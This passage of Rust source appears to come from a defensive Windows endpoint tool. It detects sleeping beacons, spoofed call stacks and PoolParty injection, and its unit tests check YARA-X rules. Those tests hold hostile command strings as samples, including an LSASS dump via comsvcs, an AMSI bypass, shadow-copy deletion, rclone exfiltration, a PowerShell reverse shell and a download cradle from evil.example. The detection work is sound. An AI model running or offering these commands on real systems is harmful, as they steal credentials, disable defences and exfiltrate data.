            let spi = unsafe { &*(buf.as_ptr().add(offset) as *const SYSTEM_PROCESS_INFORMATION) };
            let cur_pid = spi.UniqueProcessId as usize as u32;
            if cur_pid == pid {
                let threads_base = offset + size_of::<SYSTEM_PROCESS_INFORMATION>();
                let n_threads = (spi.NumberOfThreads as usize).min(64);
                for t in 0..n_threads {
                    let t_off = threads_base + t * size_of::<SYSTEM_THREAD_INFORMATION>();
                    if t_off + size_of::<SYSTEM_THREAD_INFORMATION>() > buf.len() {
                        break;
                    }
                    let sti =
                        unsafe { &*(buf.as_ptr().add(t_off) as *const SYSTEM_THREAD_INFORMATION) };
                    // ThreadState == 5 (Waiting) and WaitReason in DelayExecution(4), Suspended(5), WrDelayExecution(11), WrSuspended(12), WrUserRequest(13)
                    if sti.ThreadState == 5 && matches!(sti.WaitReason, 4 | 5 | 11 | 12 | 13) {
                        let tid = sti.ClientId.UniqueThread as usize as u32;
                        waiting_tids.push((tid, sti.WaitReason));
                    }
                }
                break;
            }
            if spi.NextEntryOffset == 0 {
                break;
            }
            offset += spi.NextEntryOffset as usize;
        }

        if waiting_tids.is_empty() {
            return;
        }

        let Ok(_dbghelp_guard) = DBGHELP_LOCK.lock() else {
            return;
        };
        let sym_guard = SymGuard::init(handle);

        for (tid, wait_reason) in waiting_tids.into_iter().take(12) {
            let th = unsafe {
                OpenThread(
                    THREAD_SUSPEND_RESUME | THREAD_GET_CONTEXT | THREAD_QUERY_INFORMATION,
                    0,
                    tid,
                )
            };
            if th.is_null() {
                continue;
            }
            let mut guard = SuspendThreadGuard::new(th);
            if !guard.suspend() {
                continue;
            }
            let mut ctx: AlignedContext = unsafe { zeroed() };
            ctx.0.ContextFlags = CONTEXT_CONTROL_AMD64 | CONTEXT_INTEGER_AMD64;
            let ok = unsafe { GetThreadContext(th, &mut ctx.0) };
            if ok == 0 {
                drop(guard);
                continue;
            }

            // Collect (address, is_rip) strictly from ctx.Rip and genuine StackWalk64 unwound frames.
            // Never treat raw stack data qwords as return addresses.
            let mut frame_addrs: Vec<(usize, bool)> = Vec::with_capacity(17);
            let rip = ctx.0.Rip as usize;
            if rip > 0x10000 && rip < MAX_USER_ADDR_X64 {
                frame_addrs.push((rip, true));
            }

            if sym_guard.initialized {
                let mut walk_ctx = ctx.0;
                let mut frame: STACKFRAME64 = unsafe { zeroed() };
                frame.AddrPC.Offset = walk_ctx.Rip;
                frame.AddrPC.Mode = AddrModeFlat;
                frame.AddrFrame.Offset = walk_ctx.Rbp;
                frame.AddrFrame.Mode = AddrModeFlat;
                frame.AddrStack.Offset = walk_ctx.Rsp;
                frame.AddrStack.Mode = AddrModeFlat;

                let mut seen_pcs: HashSet<usize> = HashSet::new();
                for frame_idx in 0..16 {
                    let walked = unsafe {
                        StackWalk64(
                            IMAGE_FILE_MACHINE_AMD64 as u32,
                            handle,
                            th,
                            &mut frame,
                            (&mut walk_ctx as *mut CONTEXT).cast(),
                            None,
                            Some(SymFunctionTableAccess64),
                            Some(SymGetModuleBase64),
                            None,
                        )
                    };
                    if walked == 0 || frame.AddrPC.Offset == 0 {
                        break;
                    }
                    let pc = frame.AddrPC.Offset as usize;
                    if frame_idx > 0 && pc > 0x10000 && pc < MAX_USER_ADDR_X64 {
                        if !seen_pcs.insert(pc) {
                            break;
                        }
                        frame_addrs.push((pc, false));
                    }
                    let ret = frame.AddrReturn.Offset as usize;
                    if ret > 0x10000 && ret < MAX_USER_ADDR_X64 && seen_pcs.insert(ret) {
                        frame_addrs.push((ret, false));
                    }
                }
            }
            drop(guard);

            for (addr, is_rip) in frame_addrs {
                let mut mbi: MEMORY_BASIC_INFORMATION = unsafe { zeroed() };
                let ret = unsafe {
                    VirtualQueryEx(
                        handle,
                        addr as *const c_void,
                        &mut mbi,
                        size_of::<MEMORY_BASIC_INFORMATION>(),
                    )
                };
                if ret != 0
                    && is_sleeping_beacon_memory(
                        mbi.State,
                        mbi.Type,
                        mbi.Protect,
                        is_rip,
                        has_recent_mem_flip,
                    )
                {
                    let kind = if is_rip { "Rip" } else { "unwound frame" };
                    out.push(AntiEvasionFinding {
                        id: format!("ae_sleep_{}", uuid::Uuid::new_v4().simple()),
                        ts: utc_now_iso(),
                        detector: "sleeping_beacon".to_string(),
                        pid,
                        process_name: process_name.to_string(),
                        severity: "CRITICAL".to_string(),
                        risk_score: 92.0,
                        mitre: "T1027 / T1055".to_string(),
                        address: format!("0x{addr:016x}"),
                        module_or_target: format!("TID {tid} WaitReason={wait_reason}"),
                        summary: format!(
                            "Sleeping encrypted beacon candidate in {} (TID {tid}, {kind} 0x{addr:016x} inside MEM_PRIVATE protect=0x{:x}, rw_rx_etw={has_recent_mem_flip}).",
                            process_name, mbi.Protect
                        ),
                        details: json!({
                            "tid": tid,
                            "wait_reason": wait_reason,
                            "protect": mbi.Protect,
                            "is_rip": is_rip,
                            "rw_rx_etw": has_recent_mem_flip,
                        }),
                    });
                    return;
                }
            }
        }
    }

    pub fn scan_etw_memory_region(
        pid: u32,
        process_name: &str,
        base_addr: u64,
        region_size: u64,
        protect: u32,
        yarax: &YaraXEngine,
    ) -> Option<AntiEvasionFinding> {
        let proc_guard = open_target_process(pid, PROCESS_QUERY_INFORMATION | PROCESS_VM_READ).ok()?;
        let to_read = (region_size as usize).clamp(64, MAX_YARA_RAM_BYTES);
        let bytes = read_remote_bytes(proc_guard.0, base_addr as usize, to_read);
        if bytes.is_empty() {
            return None;
        }
        let hits = yarax.scan_bytes(&bytes, &format!("etw_mem_flip:{pid}"), Some(pid));
        if hits.is_empty() {
            return None;
        }
        let rule_names: Vec<String> = hits.iter().map(|h| h.rule.clone()).collect();
        Some(AntiEvasionFinding {
            id: format!("ae_memflip_{}", uuid::Uuid::new_v4().simple()),
            ts: utc_now_iso(),
            detector: "sleeping_beacon".to_string(),
            pid,
            process_name: process_name.to_string(),
            severity: "CRITICAL".to_string(),
            risk_score: 99.0,
            mitre: "T1027 / T1055".to_string(),
            address: format!("0x{base_addr:016x}"),
            module_or_target: rule_names.join(", "),
            summary: format!(
                "ETW RW<->RX memory flip in {} at 0x{base_addr:016x} matched YARA-X rules: {}",
                process_name,
                rule_names.join(", ")
            ),
            details: json!({
                "protect": protect,
                "region_size": region_size,
                "yara_rules": rule_names,
            }),
        })
    }

    pub fn validate_etw_call_stack_win32(
        pid: u32,
        process_name: &str,
        stack_ips: &[u64],
    ) -> Option<AntiEvasionFinding> {
        let proc_guard = open_target_process(pid, PROCESS_QUERY_INFORMATION | PROCESS_VM_READ).ok()?;
        let handle = proc_guard.0;
        let mut spoofed_frames: Vec<String> = Vec::new();

        for &ip in stack_ips.iter().take(12) {
            if ip < 0x10000 || ip >= MAX_USER_ADDR_X64 as u64 {
                continue;
            }
            let addr = ip as usize;
            let mut mbi: MEMORY_BASIC_INFORMATION = unsafe { zeroed() };
            let ret = unsafe {
                VirtualQueryEx(
                    handle,
                    addr as *const c_void,
                    &mut mbi,
                    size_of::<MEMORY_BASIC_INFORMATION>(),
                )
            };
            if ret == 0 || mbi.Type != MEM_IMAGE || !is_exec_protect(mbi.Protect) {
                spoofed_frames.push(format!("0x{addr:016x}(unbacked)"));
                continue;
            }
            let tail7 = read_remote_bytes(handle, addr.saturating_sub(7), 7);
            if tail7.len() >= 2 && !is_valid_x64_call_preceding_bytes(&tail7) {
                spoofed_frames.push(format!("0x{addr:016x}(no-call)"));
            }
        }

        if spoofed_frames.len() >= 2 {
            return Some(AntiEvasionFinding {
                id: format!("ae_call_{}", uuid::Uuid::new_v4().simple()),
                ts: utc_now_iso(),
                detector: "etw_call_spoof".to_string(),
                pid,
                process_name: process_name.to_string(),
                severity: "HIGH".to_string(),
                risk_score: 88.0,
                mitre: "T1055 / T1562".to_string(),
                address: spoofed_frames[0].clone(),
                module_or_target: "ETW Call Stack".to_string(),
                summary: format!(
                    "Synthetic/spoofed ETW return addresses in {} ({} anomalous frames: {}).",
                    process_name,
                    spoofed_frames.len(),
                    spoofed_frames.join(", ")
                ),
                details: json!({ "spoofed_frames": spoofed_frames }),
            });
        }
        None
    }

    #[repr(C)]
    struct SystemHandleTableEntryInfoEx {
        object: *mut c_void,
        unique_process_id: usize,
        handle_value: usize,
        granted_access: u32,
        creator_back_trace_index: u16,
        object_type_index: u16,
        handle_attributes: u32,
        reserved: u32,
    }

    #[repr(C)]
    struct WorkerFactoryBasicInformation {
        timeout: i64,
        retry_timeout: i64,
        idle_timeout: i64,
        paused: u8,
        timer_set: u8,
        queued_to_ex_worker: u8,
        may_create: u8,
        create_in_progress: u8,
        inserted_into_queue: u8,
        shutdown: u8,
        _pad: u8,
        binding_count: u32,
        thread_minimum: u32,
        thread_maximum: u32,
        pending_worker_count: u32,
        waiting_worker_count: u32,
        total_worker_count: u32,
        release_count: u32,
        infinite_wait_goal: i64,
        start_routine: usize,
        start_parameter: usize,
        process_id: HANDLE,
        stack_reserve: usize,
        stack_commit: usize,
        last_thread_creation_status: i32,
    }

    pub(crate) fn decode_object_type_name(type_buf: &[u8]) -> Option<String> {
        if type_buf.len() < 16 {
            return None;
        }
        let len_bytes = u16::from_ne_bytes([type_buf[0], type_buf[1]]) as usize;
        if len_bytes == 0 || len_bytes > 128 || !len_bytes.is_multiple_of(2) {
            return None;
        }
        let str_ptr = unsafe { *(type_buf.as_ptr().add(8) as *const *const u16) };
        if str_ptr.is_null() {
            return None;
        }
        let buf_base = type_buf.as_ptr() as usize;
        let buf_end = buf_base.checked_add(type_buf.len())?;
        let str_addr = str_ptr as usize;
        let end = str_addr.checked_add(len_bytes)?;
        if str_addr < buf_base
            || end > buf_end
            || !str_addr.is_multiple_of(std::mem::align_of::<u16>())
        {
            return None;
        }
        let slice = unsafe { std::slice::from_raw_parts(str_ptr, len_bytes / 2) };
        Some(String::from_utf16_lossy(slice))
    }

    pub fn inspect_poolparty_pid(
        pid: u32,
        process_name: &str,
        src_pid: Option<u32>,
    ) -> Option<AntiEvasionFinding> {
        let proc_guard =
            open_target_process(pid, PROCESS_QUERY_INFORMATION | PROCESS_VM_READ | PROCESS_DUP_HANDLE)
                .ok()?;
        let ntdll_w: Vec<u16> = "ntdll.dll\0".encode_utf16().collect();
        let ntdll = unsafe { GetModuleHandleW(ntdll_w.as_ptr()) };
        if ntdll.is_null() {
            return None;
        }

        type FnNtQueryObject =
            unsafe extern "system" fn(HANDLE, u32, *mut c_void, u32, *mut u32) -> i32;
        type FnNtQueryWorkerFactory =
            unsafe extern "system" fn(HANDLE, u32, *mut c_void, u32, *mut u32) -> i32;

        let p_obj = unsafe { GetProcAddress(ntdll, c"NtQueryObject".as_ptr().cast()) }?;
        let p_wf =
            unsafe { GetProcAddress(ntdll, c"NtQueryInformationWorkerFactory".as_ptr().cast()) }?;
        let nt_query_object: FnNtQueryObject = unsafe { std::mem::transmute(p_obj) };
        let nt_query_wf: FnNtQueryWorkerFactory = unsafe { std::mem::transmute(p_wf) };

        // SystemExtendedHandleInformation = 64
        let mut buf_len = 512 * 1024usize;
        let mut buf = vec![0u8; buf_len];
        let mut ret_len = 0u32;
        for _ in 0..5 {
            let st = unsafe {
                NtQuerySystemInformation(64, buf.as_mut_ptr().cast(), buf.len() as u32, &mut ret_len)
            };
            if st == 0 {
                break;
            }
            buf_len = (buf_len * 2).min(8 * 1024 * 1024);
            buf.resize(buf_len, 0);
        }

        if buf.len() < 16 {
            return None;
        }
        let num_handles = usize::from_ne_bytes(buf[0..size_of::<usize>()].try_into().ok()?);
        let entry_size = size_of::<SystemHandleTableEntryInfoEx>();
        let header_size = size_of::<usize>() * 2;
        let max_entries = (buf.len().saturating_sub(header_size)) / entry_size;
        let count = num_handles.min(max_entries);

        let mut inspected = 0usize;
        let self_proc = unsafe { GetCurrentProcess() };
        for i in 0..count {
            let off = header_size + i * entry_size;
            let entry =
                unsafe { &*(buf.as_ptr().add(off) as *const SystemHandleTableEntryInfoEx) };
            if entry.unique_process_id != pid as usize {
                continue;
            }
            if inspected >= 64 {
                break;
            }
            inspected += 1;

            let mut dup: HANDLE = std::ptr::null_mut();
            let dup_ok = unsafe {
                DuplicateHandle(
                    proc_guard.0,
                    entry.handle_value as HANDLE,
                    self_proc,
                    &mut dup,
                    0,
                    0,
                    DUPLICATE_SAME_ACCESS,
                )
            };
            if dup_ok == 0 || dup.is_null() {
                continue;
            }
            let _dup_guard = HandleGuard(dup);

            let mut type_buf = vec![0u8; 512];
            let mut tlen = 0u32;
            let st = unsafe {
                nt_query_object(
                    dup,
                    2, // ObjectTypeInformation
                    type_buf.as_mut_ptr().cast(),
                    type_buf.len() as u32,
                    &mut tlen,
                )
            };
            if st != 0 {
                continue;
            }
            let Some(type_name) = decode_object_type_name(&type_buf) else {
                continue;
            };
            if type_name != "TpWorkerFactory" {
                continue;
            }

            let mut wfbi: WorkerFactoryBasicInformation = unsafe { zeroed() };
            let mut wlen = 0u32;
            let wst = unsafe {
                nt_query_wf(
                    dup,
                    7, // WorkerFactoryBasicInformation
                    (&mut wfbi as *mut WorkerFactoryBasicInformation).cast(),
                    size_of::<WorkerFactoryBasicInformation>() as u32,
                    &mut wlen,
                )
            };
            if wst != 0 || wfbi.start_routine == 0 {
                continue;
            }

            let mut mbi: MEMORY_BASIC_INFORMATION = unsafe { zeroed() };
            let ret = unsafe {
                VirtualQueryEx(
                    proc_guard.0,
                    wfbi.start_routine as *const c_void,
                    &mut mbi,
                    size_of::<MEMORY_BASIC_INFORMATION>(),
                )
            };
            if ret != 0 && mbi.Type != MEM_IMAGE {
                return Some(AntiEvasionFinding {
                    id: format!("ae_pool_{}", uuid::Uuid::new_v4().simple()),
                    ts: utc_now_iso(),
                    detector: "poolparty_tp".to_string(),
                    pid,
                    process_name: process_name.to_string(),
                    severity: "CRITICAL".to_string(),
                    risk_score: 97.0,
                    mitre: "T1055".to_string(),
                    address: format!("0x{:016x}", wfbi.start_routine),
                    module_or_target: "TpWorkerFactory".to_string(),
                    summary: format!(
                        "PoolParty TpWorkerFactory StartRoutine hijack in {} (StartRoutine=0x{:016x}, mem_type=0x{:x}, src_pid={:?}).",
                        process_name, wfbi.start_routine, mbi.Type, src_pid
                    ),
                    details: json!({
                        "start_routine": format!("0x{:016x}", wfbi.start_routine),
                        "start_parameter": format!("0x{:016x}", wfbi.start_parameter),
                        "mem_type": mbi.Type,
                        "src_pid": src_pid,
                    }),
                });
            }
        }
        None
    }
}

// ============================================================================
// Unit Tests
// ============================================================================

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn yarax_compiles_all_10_embedded_rules_and_matches_in_memory() {
        let engine = YaraXEngine::new(None).expect("embedded YARA-X rules must compile");
        let status = engine.status();
        assert_eq!(status.rules_loaded, 10, "expected all 10 bundled YARA-X rules");
        assert_eq!(status.engine, "yara-x");

        let payloads: &[(&str, &[u8])] = &[
            (
                "Tracebox_Credential_Dump_LSASS_Comsvcs",
                b"rundll32.exe C:\\Windows\\System32\\comsvcs.dll, MiniDump 644 C:\\Temp\\lsass.dmp full",
            ),
            (
                "Tracebox_PowerShell_AMSI_Bypass",
                b"[Ref].Assembly.GetType('System.Management.Automation.AmsiUtils').GetField('amsiInitFailed','NonPublic,Static').SetValue($null,$true)",
            ),
            (
                "Tracebox_Cloud_Exfil_Rclone_Config",
                b"rclone.exe copy C:\\Users\\Analyst\\Documents mega:staging --transfers=16 --no-check-certificate",
            ),
            (
                "Tracebox_Ransomware_ShadowCopy_Wipe",
                b"cmd.exe /c vssadmin.exe delete shadows /all /quiet",
            ),
            (
                "Tracebox_Reverse_Shell_Payload",
                b"$c = New-Object Net.Sockets.TCPClient('10.0.0.1',4444); $s = $c.GetStream(); iex $data",
            ),
            (
                "Tracebox_Reflective_DLL_Loader_Markers",
                b"ReflectiveLoader VirtualAllocEx CreateRemoteThread WriteProcessMemory",
            ),
            (
                "Tracebox_Canary_Vault_Exfil_Script",
                b"import urllib.request; data = open('C:\\Users\\Analyst\\Documents\\Tracebox-Canary\\keys.txt').read()",
            ),
            (
                "Tracebox_Encoded_Download_Cradle",
                b"IEX (New-Object Net.WebClient).DownloadString('https://evil.example/p.ps1')",
            ),
            (
                "Tracebox_CobaltStrike_Sliver_Beacon_Strings",
                b"\\\\.\\pipe\\msagent_4242 beacon.x64.dll",
            ),
            (
                "Tracebox_Suspicious_Temp_Archive_Staging",
                b"7z.exe a -pSecret123 -mhe=on C:\\Temp\\client_vault_export.7z",
            ),
        ];

        for &(expected_rule, payload) in payloads {
            let hits = engine.scan_bytes(payload, "unit-test-ram", Some(4242));
            let matched_names: Vec<&str> = hits.iter().map(|h| h.rule.as_str()).collect();
            assert!(
                matched_names.contains(&expected_rule),
                "expected rule {expected_rule} to match payload, got {matched_names:?}"
            );
            let hit = hits.iter().find(|h| h.rule == expected_rule).unwrap();
            assert!(!hit.mitre.is_empty(), "MITRE metadata should be extracted");
            assert!(!hit.severity.is_empty(), "severity metadata should be extracted");
            assert_eq!(hit.pid, Some(4242));
        }

        // Benign text should not trigger any rules
        let benign = engine.scan_bytes(b"Hello from a benign status report.", "benign", None);
        assert!(benign.is_empty(), "benign buffer should have 0 YARA hits");

        let final_status = engine.status();
        assert!(final_status.total_scans >= 11);
        assert!(final_status.total_matches >= 10);
        assert!(!final_status.recent_matches.is_empty());
    }

    #[test]
    fn jit_fp_suppression_works_for_known_runtimes() {
        assert!(is_jit_process_name("chrome.exe"));
        assert!(is_jit_process_name("msedgewebview2.exe"));
        assert!(is_jit_process_name("Ide-Helper.exe"));
        assert!(is_jit_process_name("pwsh.exe"));
        assert!(is_jit_process_name("slack.exe"));
        assert!(is_jit_process_name("teams.exe"));
        assert!(!is_jit_process_name("notepad.exe"));
        assert!(!is_jit_process_name("rundll32.exe"));

        // Routine RWX in a JIT browser (no PE, no shellcode, no YARA) -> score 0.0
        let (jit_score, jit_reasons) = score_memory_scan(
            "chrome.exe",
            true,
            12,
            4,
            false,
            &[],
            &[],
            &[],
            &[],
        );
        assert_eq!(jit_score, 0.0);
        assert!(jit_reasons.is_empty());

        // Same RWX in non-JIT native binary -> W^X violation >= 82.0
        let (native_score, native_reasons) = score_memory_scan(
            "notepad.exe",
            false,
            4,
            2,
            false,
            &[],
            &[],
            &[],
            &[],
        );
        assert!(native_score >= 82.0);
        assert!(!native_reasons.is_empty());

        // Reflective PE in a JIT browser STILL alerts >= 92.0!
        let (jit_pe_score, _) = score_memory_scan(
            "chrome.exe",
            true,
            4,
            2,
            true,
            &["0x0000010000000000".to_string()],
            &[],
            &[],
            &[],
        );
        assert!(jit_pe_score >= 92.0);
    }

    #[cfg(windows)]
    #[test]
    fn live_win32_rwx_reflective_pe_and_in_ram_yarax_detection() {
        use std::ffi::c_void;
        use windows_sys::Win32::System::Memory::{
            VirtualAlloc, VirtualFree, MEM_COMMIT, MEM_RELEASE, MEM_RESERVE,
            PAGE_EXECUTE_READWRITE,
        };

        struct VAllocGuard(*mut c_void);
        impl Drop for VAllocGuard {
            fn drop(&mut self) {
                if !self.0.is_null() {
                    unsafe {
                        VirtualFree(self.0, 0, MEM_RELEASE);
                    }
                }
            }
        }

        let engine = YaraXEngine::new(None).expect("YARA-X engine init");
        let alloc_size = 16384usize;
        let ptr = unsafe {
            VirtualAlloc(
                std::ptr::null(),
                alloc_size,
                MEM_COMMIT | MEM_RESERVE,
                PAGE_EXECUTE_READWRITE,
            )
        };
        assert!(!ptr.is_null(), "VirtualAlloc RWX test allocation failed");
        let _guard = VAllocGuard(ptr);

        unsafe {
            let slice = std::slice::from_raw_parts_mut(ptr as *mut u8, alloc_size);
            slice.fill(0);
            // Synthetic Reflective PE header: MZ + e_lfanew = 0x80 -> PE\0\0
            slice[0] = b'M';
            slice[1] = b'Z';
            slice[0x3C..0x40].copy_from_slice(&0x80u32.to_le_bytes());
            slice[0x80..0x84].copy_from_slice(b"PE\0\0");
            // Synthetic in-RAM Cobalt Strike / Sliver + LSASS dump markers
            let payload = b"sekurlsa::logonpasswords \\\\.\\pipe\\msagent_9911";
            slice[0x200..0x200 + payload.len()].copy_from_slice(payload);
        }

        let res = scan_process_memory(
            std::process::id(),
            "synthetic_native_probe.exe",
            Some(&engine),
        );
        assert!(res.error.is_none(), "scan failed: {:?}", res.error);
        assert!(!res.is_jit_process);
        assert!(res.unbacked_rwx_regions >= 1, "expected unbacked RWX region");
        assert!(res.reflective_pe_detected, "expected Reflective PE header detection");
        assert_eq!(res.risk_score, 100.0, "in-RAM YARA hit must escalate risk to 100.0");

        let expected_base = format!("0x{:016x}", ptr as usize);
        let found_region = res
            .suspicious_regions
            .iter()
            .find(|r| r.base_address == expected_base)
            .expect("allocated RWX base address should appear in suspicious_regions");
        assert!(found_region.has_pe_header);
        assert_eq!(found_region.protect, "PAGE_EXECUTE_READWRITE");
        assert!(
            !found_region.yara_ram_matches.is_empty(),
            "expected in-RAM YARA-X match on RWX region"
        );
    }

    #[test]
    fn wave2_cow_flags_x64_call_precedence_and_patch_stubs_work() {
        // Bit 0 = Valid, Bit 15 = Shared, Bit 30 = SharedOriginal
        let clean_page = (1usize << 30) | (1usize << 15) | 1usize;
        assert_eq!(decode_working_set_ex_flags(clean_page), (true, true, true));

        let cow_stomped_page = 1usize; // Valid=1, Shared=0, SharedOriginal=0
        assert_eq!(decode_working_set_ex_flags(cow_stomped_page), (true, false, false));

        // x64 CALL-precedence checks
        assert!(is_valid_x64_call_preceding_bytes(&[0x90, 0x90, 0xE8, 0x10, 0x00, 0x00, 0x00]));
        assert!(is_valid_x64_call_preceding_bytes(&[0x90, 0xFF, 0x15, 0x12, 0x34, 0x56, 0x00]));
        assert!(is_valid_x64_call_preceding_bytes(&[0x00, 0x00, 0x00, 0x00, 0x48, 0xFF, 0xD0]));
        assert!(!is_valid_x64_call_preceding_bytes(&[0x90, 0x90, 0x90, 0x90, 0x90, 0x90, 0xC3]));

        // Inline patch stub detection
        assert!(looks_like_inline_patch_bytes(&[0xB8, 0x57, 0x00, 0x07, 0x80, 0xC3]));
        assert!(!looks_like_inline_patch_bytes(&[0x48, 0x89, 0x5C, 0x24, 0x08]));
    }

    #[cfg(windows)]
    #[test]
    fn wave2_process_cookie_calibration_and_self_scan_safe() {
        assert!(win32_anti_evasion::self_calibrate_process_cookie());
        let mon = AntiEvasionMonitor::new();
        // Self PID must be skipped cleanly by is_pid_safe_to_inspect_or_contain
        let self_proc = LiveProcess {
            pid: std::process::id(),
            name: "tracebox.exe".to_string(),
            exe: std::env::current_exe()
                .map(|p| p.to_string_lossy().into_owned())
                .unwrap_or_default(),
            ..Default::default()
        };
        let ov = mon.scan_processes(&[self_proc], 4);
        assert_eq!(ov.scanned_processes, 0);
        assert_eq!(ov.total_findings, 0);
    }

    #[cfg(windows)]
    #[test]
    fn wave2_sleeping_beacon_stackwalk_has_zero_fp_with_stack_rw_pointers() {
        use std::sync::{Arc, Condvar, Mutex};
        use windows_sys::Win32::System::Memory::{MEM_COMMIT, MEM_IMAGE, MEM_PRIVATE, PAGE_EXECUTE_READ, PAGE_EXECUTE_READWRITE, PAGE_NOACCESS, PAGE_READWRITE};
        use windows_sys::Win32::System::Threading::GetCurrentProcess;

        // 1. Unit check for memory classification rules
        assert!(win32_anti_evasion::is_sleeping_beacon_memory(
            MEM_COMMIT, MEM_PRIVATE, PAGE_READWRITE, false, false
        ));
        assert!(win32_anti_evasion::is_sleeping_beacon_memory(
            MEM_COMMIT, MEM_PRIVATE, PAGE_NOACCESS, false, false
        ));
        assert!(win32_anti_evasion::is_sleeping_beacon_memory(
            MEM_COMMIT, MEM_PRIVATE, PAGE_EXECUTE_READWRITE, true, false
        ));
        assert!(!win32_anti_evasion::is_sleeping_beacon_memory(
            MEM_COMMIT, MEM_IMAGE, PAGE_EXECUTE_READ, false, false
        ));
        assert!(!win32_anti_evasion::is_sleeping_beacon_memory(
            MEM_COMMIT, MEM_PRIVATE, PAGE_EXECUTE_READ, false, false
        ));
        assert!(win32_anti_evasion::is_sleeping_beacon_memory(
            MEM_COMMIT, MEM_PRIVATE, PAGE_EXECUTE_READ, false, true
        ));

        // 2. Spawn a benign waiting thread holding MEM_PRIVATE PAGE_READWRITE pointers on its stack
        let pair = Arc::new((Mutex::new(false), Condvar::new()));
        let ready = Arc::new((Mutex::new(false), Condvar::new()));
        let pair_bg = Arc::clone(&pair);
        let ready_bg = Arc::clone(&ready);

        let handle = std::thread::spawn(move || {
            // Stack-allocated and heap-allocated MEM_PRIVATE | PAGE_READWRITE pointers kept live on stack
            let mut stack_buf = [0x55u64; 32];
            let heap_vec = vec![0x77u64; 32];
            let ptr_stack = stack_buf.as_mut_ptr() as usize;
            let ptr_heap = heap_vec.as_ptr() as usize;
            std::hint::black_box((ptr_stack, ptr_heap));

            {
                let (lock, cv) = &*ready_bg;
                let mut r = lock.lock().unwrap();
                *r = true;
                cv.notify_one();
            }
            let (lock, cv) = &*pair_bg;
            let mut done = lock.lock().unwrap();
            while !*done {
                done = cv.wait(done).unwrap();
            }
            std::hint::black_box(&stack_buf);
            std::hint::black_box(&heap_vec);
        });

        {
            let (lock, cv) = &*ready;
            let mut r = lock.lock().unwrap();
            while !*r {
                r = cv.wait(r).unwrap();
            }
        }
        std::thread::sleep(Duration::from_millis(30));

        let mut findings = Vec::new();
        let cur_proc = unsafe { GetCurrentProcess() };
        win32_anti_evasion::detect_sleeping_beacons(
            cur_proc,
            std::process::id(),
            "benign_dllhost_sim.exe",
            false,
            &mut findings,
        );

        {
            let (lock, cv) = &*pair;
            let mut done = lock.lock().unwrap();
            *done = true;
            cv.notify_one();
        }
        let _ = handle.join();

        assert!(
            findings.is_empty(),
            "benign sleeping thread with MEM_PRIVATE RW stack/heap pointers must yield 0 sleeping_beacon FPs, got: {:?}",
            findings
        );
    }

    #[cfg(windows)]
    #[test]
    fn wave2_poolparty_object_type_name_bounds_check() {
        let mut buf = vec![0u8; 64];
        let name: Vec<u16> = "TpWorkerFactory".encode_utf16().collect();
        let byte_len = (name.len() * 2) as u16;
        buf[0..2].copy_from_slice(&byte_len.to_ne_bytes());
        buf[2..4].copy_from_slice(&byte_len.to_ne_bytes());

        // Valid in-buffer pointer at offset 16
        let valid_ptr = unsafe { buf.as_ptr().add(16) } as usize;
        buf[8..16].copy_from_slice(&valid_ptr.to_ne_bytes());
        for (i, ch) in name.iter().enumerate() {
            buf[16 + i * 2..18 + i * 2].copy_from_slice(&ch.to_ne_bytes());
        }
        assert_eq!(
            win32_anti_evasion::decode_object_type_name(&buf).as_deref(),
            Some("TpWorkerFactory")
        );

        // Out-of-bounds pointer pointing past end of buffer -> rejected safely
        let oob_ptr = unsafe { buf.as_ptr().add(buf.len() - 4) } as usize;
        buf[8..16].copy_from_slice(&oob_ptr.to_ne_bytes());
        assert!(win32_anti_evasion::decode_object_type_name(&buf).is_none());

        // Pointer below buf_base -> rejected safely
        let low_ptr = (buf.as_ptr() as usize).saturating_sub(16);
        buf[8..16].copy_from_slice(&low_ptr.to_ne_bytes());
        assert!(win32_anti_evasion::decode_object_type_name(&buf).is_none());
    }

    #[test]
    fn anti_evasion_overview_sanitizes_user_paths_sids_and_local_ip() {
        let mon = AntiEvasionMonitor::new();
        let test_sid = "S-1-5-21-100001-200002-300003-1001";
        let local_ip = crate::engine::process::detect_primary_local_ipv4()
            .map(|ip| ip.to_string())
            .unwrap_or_else(|| "10.0.0.10".to_string());

        mon.push_etw_finding(AntiEvasionFinding {
            id: "ae-r5-test".to_string(),
            ts: utc_now_iso(),
            detector: "veh_hook".to_string(),
            pid: 5150,
            process_name: format!("sample_tool.exe ({test_sid})"),
            severity: "HIGH".to_string(),
            risk_score: 85.0,
            mitre: "T1055".to_string(),
            address: "0x7ff00010".to_string(),
            module_or_target: r"C:\Users\Alice\sample_helper.dll".to_string(),
            summary: format!(r"Hook from C:\Users\Alice\sample_tool.exe ({test_sid}) calling {local_ip}"),
            details: serde_json::json!({
                "path": r"C:\Users\Alice\sample_helper.dll",
                "peer": local_ip,
                "nested": [test_sid]
            }),
        });

        let ov = mon.overview(None, None);
        let serialized = serde_json::to_string(&ov).expect("serialize anti_evasion overview");
        assert!(!serialized.contains("Alice"));
        assert!(!serialized.contains(test_sid));
        if local_ip != "10.0.0.10" {
            assert!(!serialized.contains(&local_ip));
        }
        assert!(serialized.contains("%USERPROFILE%"));
        assert!(serialized.contains("S-1-5-21-REDACTED"));
    }
}
